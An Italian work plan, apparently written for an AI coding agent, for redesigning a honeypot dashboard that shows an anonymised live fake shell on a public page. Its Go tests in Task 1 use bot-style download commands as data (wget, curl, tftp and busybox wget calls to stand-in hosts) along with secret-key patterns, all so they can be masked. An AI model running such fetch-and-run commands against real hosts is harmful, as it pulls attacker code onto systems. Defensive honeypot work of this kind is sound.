# Rifacimento estetico della dashboard — piano di lavoro

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Obiettivo:** in alto il globo con la fake shell in diretta, anche sulla pagina pubblica ma anonimizzata dal server; le sezioni riordinate; il timelapse che parte dal primo attacco.

**Architettura:**
- Il brain (Go) aggiunge una vista pubblica della fake shell (`brain/publicshell.go`), cioè sessioni live e ultimo replay già ripuliti. La manda nello stato pubblico e nello stream pubblico, al massimo una volta al secondo.
- `tlView` fa partire il timelapse dal primo evento.
- Tutto il resto è in `brain/public/index.html`: un file solo, three.js già incluso, nessuna build.

**Tecnologie:** Go (stdlib), HTML/CSS/JS vanilla, three.js (già presente).

**Spec:** `docs/superpowers/specs/2026-12-14-dashboard-redesign-design.md`

## Vincoli globali

- Tutto il frontend resta in `brain/public/index.html` (`//go:embed`); nessuna libreria nuova, nessuna build.
- L'anonimizzazione la fa il server, mai il browser: nessun IP intero, URL, host di download, email o chiave deve arrivare a `/public/api/state` o a `/public/api/events`.
- Palette e caratteri invariati: Chakra Petch, JetBrains Mono, `--rd` `#ff2a5f`, `--cy` `#18f0ff`, giallo, viola `#b46bff`.
- Interfaccia, codice, commenti, commit e PR in inglese.
- Nei test usare indirizzi di documentazione (198.51.100.0/24, 203.0.113.0/24) e host `.example`; nessun dato raccolto.
- Con `prefers-reduced-motion: reduce`: niente lampi, conteggi, replay animato né archi fantasma. Il globo ruota già solo senza questa preferenza.
- Lo stream pubblico regge fino a 300 client: gli aggiornamenti `live` pubblici al massimo 1 al secondo.
- Niente deve sparire dalla pagina: ogni sezione si sposta o si chiude, non si toglie.
- Prima di dire finito: `cd brain && go vet ./... && go test ./...` (più i test di lures e Python, come la CI).

## Punti di attenzione per la revisione

1. **Comando di download con l'host nudo nella risposta**, per esempio `wget evil.example/x.sh` con l'output `Resolving evil.example...`. L'host va nascosto anche nell'output, non solo nel comando. Test in Task 1.
2. **ID di sessione che contiene l'IP** (`oneoff-198.51.100.7`). L'ID pubblico non deve contenere né lasciar ricavare l'IP. Test in Task 1.
3. **Un bot che manda 40 comandi in 2 secondi.** Lo stream pubblico riceve al massimo 2 messaggi `live` (uno subito, uno alla fine della finestra), e l'ultimo riflette lo stato finale. Test in Task 2.
4. **Timelapse con migliaia di eventi nello stesso minuto.** Nessuno viene scartato e il conteggio finale è uguale a `events.length`. Verifica nel browser in Task 7.
5. **Pagina pubblica senza nessuna sessione mai avvenuta** (installazione nuova). Il pannello mostra un testo tranquillo, non un errore né un pannello vuoto. Verifica in Task 5.

---

### Task 1: Vista pubblica della fake shell (brain)

**File:**
- Crea: `brain/publicshell.go`, `brain/publicshell_test.go`
- Modifica: `brain/live.go`, cioè `ReplayInfo` più il campo `Banned bool \`json:"banned"\`` e il metodo `replayInfoView`.

**Interfacce prodotte:**
- `func maskShellText(s string, hosts []string, n int) string`: nell'ordine applica `reURL` → `[link]`, ogni host della lista → `[link]`, chiavi → `[key]`, `reEmail` → `[email]`, IPv4 → `a.b.x.x`; poi tronca a `n` rune con `…` **conservando gli a capo** (non usare `cut`, che li toglie).
- `func downloadHosts(cmd string) []string`: per ogni segmento del comando (separato da `;`, `&&`, `||`, `|`) che inizia con `wget`, `curl`, `tftp`, `ftpget` o `busybox wget`, restituisce gli argomenti che non iniziano con `-` e hanno la forma `host[:porta][/percorso]`, dove host è un nome con un punto e un TLD di lettere oppure un IPv4. Restituisce sia l'argomento intero sia l'host da solo, così si nasconde anche nell'output.
- `var reKey`: `AKIA[0-9A-Z]{16}`, `sk-[A-Za-z0-9_-]{16,}`, `ghp_[A-Za-z0-9]{20,}`, `\b[A-Za-z0-9/+]{40}\b`. Gli hash esadecimali da 40 caratteri diventano anche loro `[key]`: è accettato.
- `func publicCmds(c []Cmd) []Cmd`: per ogni comando chiama `downloadHosts`; poi `Cmd` diventa `maskShellText(cmd, hosts, 120)` e `Out` diventa `maskShellText(out, hosts, 300)`.
- `func (b *brain) publicID(id string) string`: le prime 12 cifre esadecimali di HMAC-SHA256 dell'id, con una chiave casuale di 32 byte (`b.pubKey`) creata in `newBrain` e mai salvata.
- `func (b *brain) publicLiveView() []LiveSession`: parte da `liveView()`. `IP` = `maskIP`, `ID` = `publicID`, `Client` vuoto (lo togliamo sempre in pubblico: è una scelta del piano), `Cmds` = `publicCmds`.
- `func (b *brain) replayInfoView(public bool) *ReplayInfo`: una copia di `b.S.ReplayInfo` (nil se assente) con `Banned = b.banned[ip] || b.pushed[ip]`. In pubblico anche `IP` = `maskIP` e `Client` = "".
- `func (b *brain) publicReplay() []Cmd`: `publicCmds(b.S.Replay)`.

- [ ] **Step 1: scrivi i test che falliscono** in `publicshell_test.go`

```go
func TestMaskShellText(t *testing.T) {
	cases := []struct{ in, want string; hosts []string }{
		{"wget http://evil.example/x.sh", "wget [link]", nil},
		{"Resolving evil.example (evil.example)... failed", "Resolving [link] ([link])... failed", []string{"evil.example/x.sh", "evil.example"}},
		{"echo AKIAABCDEFGHIJKLMNOP", "echo [key]", nil},
		{"ping 203.0.113.9", "ping 203.0.x.x", nil},
		{"mail admin@corp.example", "mail [email]", nil},
		{"line1\nline2", "line1\nline2", nil},
	}
	for _, c := range cases {
		if got := maskShellText(c.in, c.hosts, 300); got != c.want {
			t.Errorf("%q: got %q want %q", c.in, got, c.want)
		}
	}
	if got := maskShellText(strings.Repeat("a", 500), nil, 120); len([]rune(got)) != 120 || !strings.HasSuffix(got, "…") {
		t.Errorf("not cut to 120 runes: %d", len([]rune(got)))
	}
}

func TestDownloadHosts(t *testing.T) {
	for cmd, want := range map[string]string{
		"wget evil.example/x.sh":            "evil.example",
		"cd /tmp; curl -s -O 203.0.113.9:8080/a": "203.0.113.9",
		"tftp -g -r m 198.51.100.4":         "198.51.100.4",
		"busybox wget dl.evil.example/b":    "dl.evil.example",
	} {
		if h := downloadHosts(cmd); !slices.Contains(h, want) {
			t.Errorf("%q: %v lacks %q", cmd, h, want)
		}
	}
	if h := downloadHosts("cat /etc/os-release; ls -la"); len(h) != 0 {
		t.Errorf("no download, got %v", h)
	}
}

func TestPublicCmdsHideHostInOutput(t *testing.T) {
	got := publicCmds([]Cmd{{Cmd: "wget evil.example/x.sh", Out: "Resolving evil.example... failed"}})
	if j, _ := json.Marshal(got); strings.Contains(string(j), "evil.example") {
		t.Fatalf("host leaked: %s", j)
	}
}

func TestPublicLiveViewAnonymized(t *testing.T) {
	b := testBrain(t)
	b.cfg.BanAfterCmds = 99
	b.onShell(`{"event":{"Protocol":"SSH","SourceIp":"198.51.100.7","Status":"Start","ID":"s9","Client":"SSH-2.0-Go"}}`)
	b.onShell(`{"event":{"Protocol":"SSH","SourceIp":"198.51.100.7","Status":"Interaction","ID":"s9","Command":"wget evil.example/x.sh","CommandOutput":"AKIAABCDEFGHIJKLMNOP"}}`)
	b.onShell(directLine("d1", "nproc")) // one-off from 5.5.5.5: id is "oneoff-5.5.5.5"
	b.mu.Lock()
	j, _ := json.Marshal(b.publicLiveView())
	b.mu.Unlock()
	for _, bad := range []string{"198.51.100.7", "5.5.5.5", "evil.example", "AKIA", "SSH-2.0-Go", "oneoff-"} {
		if strings.Contains(string(j), bad) {
			t.Errorf("public live view leaks %q: %s", bad, j)
		}
	}
	if !strings.Contains(string(j), "198.51.x.x") {
		t.Errorf("masked ip missing: %s", j)
	}
}

func TestReplayInfoViewBanned(t *testing.T) {
	b := testBrain(t)
	b.mu.Lock(); defer b.mu.Unlock()
	b.finish("198.51.100.7", "", time.Now(), time.Now(), []Cmd{{Cmd: "id"}}, false)
	b.banned["198.51.100.7"] = true
	if r := b.replayInfoView(true); r == nil || !r.Banned || r.IP != "198.51.x.x" || r.Client != "" {
		t.Fatalf("public replay info: %+v", r)
	}
	if r := b.replayInfoView(false); r.IP != "198.51.100.7" {
		t.Fatalf("private replay info: %+v", r)
	}
}
```

- [ ] **Step 2: esegui** `cd brain && go test -run 'MaskShell|DownloadHosts|PublicCmds|PublicLiveView|ReplayInfoView' ./...`. Atteso: FAIL in compilazione (`undefined: maskShellText`).
- [ ] **Step 3: implementa** le interfacce qui sopra in `publicshell.go`, il campo `Banned` e `replayInfoView` in `live.go`, e `pubKey` in `newBrain`.
- [ ] **Step 4: esegui** di nuovo lo stesso comando, poi `go test ./...`. Atteso: PASS.
- [ ] **Step 5: commit** con `git add brain/publicshell.go brain/publicshell_test.go brain/live.go brain/main.go && git commit -m "Add an anonymized public view of the fake shell"`

### Task 2: Shell pubblica nello stato e nello stream (brain)

**File:**
- Modifica: `brain/main.go` (handler `state`, `send`), `brain/live.go` (`sendLive`, `finish`) e `brain/live_test.go`.

**Interfacce:**
- Usa: `publicLiveView`, `publicReplay`, `replayInfoView` (Task 1).
- Produce lo stato pubblico con `live`, `replay`, `replayIp` (mascherato) e `replayInfo`; lo stato privato ha `replayInfo` da `replayInfoView(false)`, così anche il privato ha `banned`.
- Produce gli eventi SSE pubblici `live` (stessa forma del privato) e `replay` (`{replay, ip, info}` ripuliti).
- `b.pubLiveEvery time.Duration`, per default `time.Second`, che i test possono abbassare. Il ritmo: `sendLive` manda sempre il privato. Manda il pubblico subito se dall'ultimo invio è passato almeno `pubLiveEvery`; altrimenti segna `pubLivePending` e, se non c'è già un timer, avvia `time.AfterFunc(resto, flush)`. `flush` prende `b.mu` e manda `publicLiveView()` del momento.

- [ ] **Step 1: test che falliscono.** Sostituisci `TestLiveNotOnPublicPage` con `TestLiveOnPublicPageMasked`:
  - lo stato pubblico contiene `"live":[{` e `198.51.x.x`;
  - non contiene `198.51.100.7`;
  - lo stato privato contiene ancora `198.51.100.7`.

  Aggiungi `TestPublicLiveStreamThrottled`:
  - `b.pubLiveEvery = 50*time.Millisecond`; un canale `ch := make(chan []byte, 64)` in `b.publicClients`;
  - apri una sessione e manda 10 comandi di fila;
  - entro 20 ms il canale ha esattamente 1 messaggio `event: live`;
  - dopo 120 ms ne ha 2, e l'ultimo contiene il decimo comando;
  - nessun messaggio contiene `198.51.100.7`.

  Aggiungi `TestPublicReplayEvent`: alla fine di una sessione il canale pubblico riceve `event: replay` senza l'IP intero.
- [ ] **Step 2: esegui** `go test -run 'Live|PublicReplay' ./...`. Atteso: FAIL (lo stato pubblico non ha `live`).
- [ ] **Step 3: implementa.** In `state(public)` aggiungi i quattro campi. `finish` manda il privato e il pubblico con `b.broadcast("replay", priv, pub)`. `sendLive` applica il ritmo descritto sopra.
- [ ] **Step 4: esegui** `go test ./...`. Atteso: PASS.
- [ ] **Step 5: commit** con `git commit -am "Stream the anonymized fake shell to the public page"`

### Task 3: Timelapse dal primo evento (brain)

**File:** modifica `brain/timelapse.go`; crea `brain/timelapse_test.go`.

- [ ] **Step 1: test che fallisce.** `TestTimelapseStartsAtFirstEvent`: con `b.tl = []tlPoint{{now-3600, 1, 2, 1}, {now-60, 1, 2, 2}}`, `tlView()["from"]` vale `now-3600` (`int64`). Con `b.tl` vuoto vale `now - 7*86400`.
- [ ] **Step 2: esegui** `go test -run Timelapse ./...`. Atteso: FAIL (from = now-604800).
- [ ] **Step 3: implementa:** `from = max(now-7d, int64(b.tl[0][0]))` quando ci sono eventi.
- [ ] **Step 4: esegui** `go test ./...`. Atteso: PASS.
- [ ] **Step 5: commit** con `git commit -am "Start the time-lapse at the first recorded attack"`

### Task 4: In alto, globo e pannello (layout e contatori)

**File:** modifica `brain/public/index.html` (sezione `.hero`, CSS, `draw()`).

**Interfacce prodotte (usate da Task 5 e 7):**
- Markup: `<section class="wrap hero">` con due colonne.
  - **Sinistra `.hcol`:** `#globe` (altezza `min(62vh,620px)`, prima era più bassa) e, sotto, la striscia `.kstrip` con cinque celle: `#kNow`, `#kTime`, `#kBan`, `#kAi`, `#kComm`.
  - **Destra `aside.panel#panel`:** `#liveBadge`, `#liveTabs`, `#termHead`, `#term` spostati qui dalla vecchia sezione "Fake shell", che si elimina; poi `.pfoot` con `#pBan`, `#pAi`, `#pTime`.
  - Sotto gli 820 px il pannello va sotto il globo.
- `function countTo(el, value, fmt)`: anima da quello che c'è a `value` in 600 ms con `requestAnimationFrame`. Con riduci movimento scrive subito `fmt(value)`.
- `const CALM`: le frasi al posto dello zero.
  - `now`: "no bots in the tarpit right now"
  - `ai`: "nobody in the fake shell yet"
  - `bans`: "no bans yet"
  - `community`: "no community reports yet"

  Uno zero mostra la frase al posto della cifra, in `--dim`, carattere piccolo.
- `draw()` usa `countTo` e `CALM` per i cinque contatori e per i tre di `.pfoot`. `#kComm` diventa un numero, con l'etichetta "from the community blocklist".

- [ ] **Step 1: verifica che fallisce.** Avvia il brain locale con i dati di prova (porta 8799, vedi sotto Verifica nel browser). In console, `document.querySelector('.hero #panel #term')` restituisce `null`.
- [ ] **Step 2: implementa** markup, CSS, `countTo`, `CALM` e `draw()`.
- [ ] **Step 3: verifica:**
  - `document.querySelector('.hero #panel #term')` non è null;
  - la vecchia sezione "Fake shell" non c'è più: `[...document.querySelectorAll('h2')].some(h=>h.textContent.trim()==='Fake shell')` → `false`;
  - a 1280 px il globo e il pannello stanno affiancati (screenshot);
  - a 375 px il pannello sta sotto il globo;
  - con `S.now=0; draw()` la cella mostra "no bots in the tarpit right now".
- [ ] **Step 4: commit** con `git commit -am "Put the live fake shell next to a bigger globe"`

### Task 5: I tre stati del pannello

**File:** modifica `brain/public/index.html` (`play`, `setReplay`, `drawHead`, `drawLive` e avvio `live()`/demo).

**Interfacce:**
- Usa: `#panel` (Task 4), i campi `replayInfo.banned` e `live` pubblico (Task 2).
- **Stato "qualcuno è dentro":** quello di oggi in `drawLive`, nel pannello.
- **Stato "nessuno è dentro":**
  - testa "Last visitor · `ago(end)` · banned ✓" (la spunta solo se `banned`), dove `function ago(t)` dà "just now", "N min ago", "N h ago" o "N d ago";
  - `play()` scrive il replay come oggi;
  - con riduci movimento lo scrive tutto subito, senza ciclo.
- **Lampo:**
  - `function onLive(list)` sostituisce il corpo del listener `live` e la chiamata in `live()`;
  - confronta gli IP di `list` con il Set `SEEN_LIVE`; per un IP nuovo, se `Date.now()-LAST_FLASH>60000`, aggiunge per 1,2 s la classe `.flash` a `#panel` (bordo `--rd` che pulsa una volta, `@keyframes`) e imposta `document.title='● LIVE · '+BASE_TITLE`;
  - quando `list` è vuota il titolo torna `BASE_TITLE`;
  - al primo caricamento gli IP già presenti entrano nel Set senza lampo;
  - con riduci movimento niente classe, ma il titolo cambia lo stesso.
- **Pubblico:**
  - togli `$('term').closest('.box').hidden=true` sia in `live()` sia nella demo `#public`;
  - in pubblico `ipBtn(ip)` restituisce uno `span` (niente dossier);
  - se non c'è né `live` né `replay`, la testa dice "Nobody has tried the fake shell yet." e il terminale mostra solo il prompt con il cursore.
- **Replay di una boss fight** (solo privato): il clic su `[data-boss]` chiama già `setReplay(f.cmds,f.ip)` e porta `#term` in vista. Passa anche `{ip:f.ip,country:f.country,boss:true}` come `info`, e `drawHead` con `boss` mostra "Boss fight replay · ip · country" invece di "Nobody…".

- [ ] **Step 1: verifica che fallisce.** Su `http://127.0.0.1:8799/public/`, `getComputedStyle(document.querySelector('#panel')).display` vale `none` oppure il pannello è vuoto.
- [ ] **Step 2: implementa.**
- [ ] **Step 3: verifica nel browser:**
  - **privato:** si vede il replay, la testa contiene "ago" e, se l'IP è bannato, "banned".
  - **pubblico:** il pannello è visibile e `document.body.innerText` non contiene nessun IP intero (`/\b\d{1,3}(\.\d{1,3}){3}\b/` non trova niente).
  - **lampo:** chiama `onLive([{id:'x',ip:'198.51.x.x',cmds:[],start:new Date().toISOString(),intents:[]}])`. Il pannello ha la classe `flash` e il titolo inizia con "● LIVE". Una seconda chiamata entro 60 s con un altro IP non riaggiunge la classe. `onLive([])` riporta il titolo com'era.
  - **riduci movimento** (`resize_window` con `colorScheme` non basta: emula `prefers-reduced-motion` dai DevTools, oppure forza `STILL=true` e ricarica): il replay compare già scritto.
  - **dati vuoti:** con una cartella dati nuova, la pagina pubblica mostra "Nobody has tried the fake shell yet."
- [ ] **Step 4: commit** con `git commit -am "Show live, last-visitor and public states in the shell panel"`

### Task 6: Nuovo ordine della pagina

**File:** modifica `brain/public/index.html` (markup delle sezioni, `drawBestiary`, CSS).

**Ordine finale delle `<section>`**, con gli id esistenti conservati perché il JS li usa:
1. `.hero` (Task 4); poi `.row` con Event feed (+ "Full log →") | Where they come from.
2. `#trapBox`: un solo `.box` "Traps *armed*" che contiene la griglia di `#decoyBox` e quella di `#aiBox`, con le card attive (ultimo colpo entro 24 h) in testa. Gli id interni restano, così `drawDecoys` e il codice AI non cambiano; le due vecchie `<section>` diventano `<div>` dentro `#trapBox`. Sotto c'è "The trap in three stages" come barra sottile: le tre fasi in riga, stesso `#stages`.
3. `#famBox`; `#bestBox`, dove `drawBestiary` mostra solo le specie con `n>0` e una card finale "N species still to find" al posto delle card "???"; i trofei restano dove sono dentro `#bestBox`. Poi una `.row` con `#wallBox` | `#bossBox`.
4. `#progress` (livello, XP, sfide) in una fascia compatta: una riga, esagono di 56 px. `#achBox` e `#unlockRow` stanno dentro `<details class="fold" data-fold="ach|ranks">` chiusi per default.
5. `#repBox`; la sezione "Load your events (JSON)" (`#demoBox`) compare solo in demo, cioè `hidden` quando `LIVE`.

- `function foldState()`: legge e scrive `localStorage['atlas.fold.'+key]` ('1' = aperto) sull'evento `toggle` di ogni `details.fold`.

- [ ] **Step 1: verifica che fallisce.** `[...document.querySelectorAll('main section, body > section')].map(s=>s.id||s.className)` dà l'ordine vecchio.
- [ ] **Step 2: implementa.**
- [ ] **Step 3: verifica:**
  - l'ordine degli id corrisponde alla lista qui sopra;
  - `document.body.scrollHeight` a 1280×800 sta sotto i 5.500 px (oggi ~8.300);
  - nel bestiario non c'è nessun testo "???" visibile e c'è la card "still to find";
  - aprire "Achievements", ricaricare: resta aperto;
  - nessun errore in console;
  - in privato il clic su un replay di boss fight fa scorrere fino al pannello in alto, che lo rigioca;
  - ogni sezione di prima si trova ancora: cerca gli h2 "Ranks", "Unlocks", "Achievements", "Wall of shame", "Boss fights", "Weekly reports", "Botnet families".
- [ ] **Step 4: commit** con `git commit -am "Reorder the dashboard: live first, game last and folded"`

### Task 7: Timelapse e globo mai spento (frontend)

**File:** modifica `brain/public/index.html` (`startTL`, `addArc`, `onEvent`).

**Interfacce:**
- Usa `from` da Task 3.
- `function tlSpan(sec)` restituisce `{bar, video}`:
  - sotto 90 minuti: `N minutes`;
  - sotto 36 ore: `N hours` ("1 hour");
  - sotto 6,5 giorni: `N days` ("1 day");
  - altrimenti `week`.

  `bar` = "replaying the last " + unità (per esempio "replaying the last 5 hours"). `video` = "One week of attacks on my honeypot" quando l'unità è `week`; altrimenti l'unità con la maiuscola + " of attacks on my honeypot" (per esempio "5 hours of attacks…", "One day of attacks…" per 1 giorno).
- Ritmo degli archi: il tempo sullo schermo resta proporzionale (`now = from + (to-from)*p`). Gli eventi con `ts<=now` vanno in una coda; ogni fotogramma ne estrae `max(25, ceil(coda/30))`. Non se ne scarta nessuno: togli la riga `// too many in one frame: skip the rest`. La fine arriva quando `p>=1` **e** la coda è vuota; poi tiene l'ultimo fotogramma 1,5 s, anche durante la registrazione, e chiama `stopTL`.
- La scritta della barra (`#tlBar span`) e quella del video usano `tlSpan(to-from)`.
- **Globo mai spento:**
  - `addArc(la,lo,stage,ghost=false)`: con `ghost` l'opacità di partenza è `.3` invece di `.8`;
  - `onEvent` mette `[Date.now(),lat,lon,stage]` in `RECENT`, togliendo quelli più vecchi di 1 h (massimo 300);
  - ogni 4 s, se non c'è un timelapse, non arriva un arco vero da 8 s, `RECENT` non è vuoto e non è attivo riduci movimento, chiama `addArc(...pick, true)` su un elemento a caso.

- [ ] **Step 1: verifica che fallisce.** Brain locale con `timelapse.json` di ~4 h: avvia il timelapse e campiona `$('tlCount').textContent` a 15 s. Oggi vale "0" (tutto cade alla fine).
- [ ] **Step 2: implementa.**
- [ ] **Step 3: verifica:**
  - a metà timelapse il conteggio è tra il 30% e il 70% degli eventi;
  - alla fine `tlCount` è uguale a `TLD.events.length`;
  - la barra dice "replaying the last 4 hours" (o il numero vero);
  - con `TLD={from:0,to:60,events:Array.from({length:5000},(_,i)=>[30,45,9,1])}` (tutti nello stesso istante) arriva alla fine con il conteggio 5000;
  - "Record video" scarica un file la cui intestazione dice "N hours of attacks";
  - senza eventi per 10 s compare almeno un arco fantasma (conta gli archi nel gruppo three.js, oppure guarda lo screenshot).
- [ ] **Step 4: commit** con `git commit -am "Replay the time-lapse from the first attack without dropping arcs"`

### Task 8: Rifinitura, documentazione e verifica finale

**File:** modifica `README.md` (screenshot e descrizione della dashboard, sezione pagina pubblica: ora mostra la fake shell anonimizzata) e `docs/images/` se ci sono screenshot della dashboard.

- [ ] **Step 1:** aggiorna il README: la pagina pubblica mostra la fake shell in diretta anonimizzata (IP accorciati, link, host, email e chiavi nascosti). Rifai lo screenshot della dashboard dal brain locale se `docs/images` ne contiene uno.
- [ ] **Step 2:** esegui `cd brain && go vet ./... && go test ./...`, `cd ../lures && go vet ./... && go test ./...` e `python3 -m unittest discover -s scripts -p 'test_*.py'`. Atteso: tutto PASS.
- [ ] **Step 3:** giro completo nel browser, privato e `/public/`, a 1280 e 375 px: nessun errore in console; il pannello nei tre stati; timelapse dall'inizio alla fine.
- [ ] **Step 4: commit** con `git commit -am "Document the redesigned dashboard"`
- [ ] **Step 5 (con l'ok dell'utente):** il comando combinato di sempre. Push del branch, `gh pr create`, `gh pr merge --merge`, `gh release create v1.8.0`, `gh run watch`. Poi `atlas-ice update` sul server, e verifica dal vivo che `/public/api/state` non contenga IP interi.

## Verifica nel browser (vale per i Task 4–8)

- Brain locale già usato in questa sessione: `http://127.0.0.1:8799/`, con una cartella dati che contiene copie di `state.json`, `timelapse.json`, `events`, `geo.json`, `seen.json` e `week.json`. Sono dati di attaccanti, restano nello scratchpad e non vanno mai committati.
- Dopo ogni modifica a `index.html` va ricompilato e riavviato, perché la pagina è incorporata nel binario.
- Pagina pubblica: avvia il brain con la pagina pubblica attiva e apri `/public/`. La demo `#public` vale solo per l'aspetto, non per l'anonimizzazione, che si prova con i test Go.
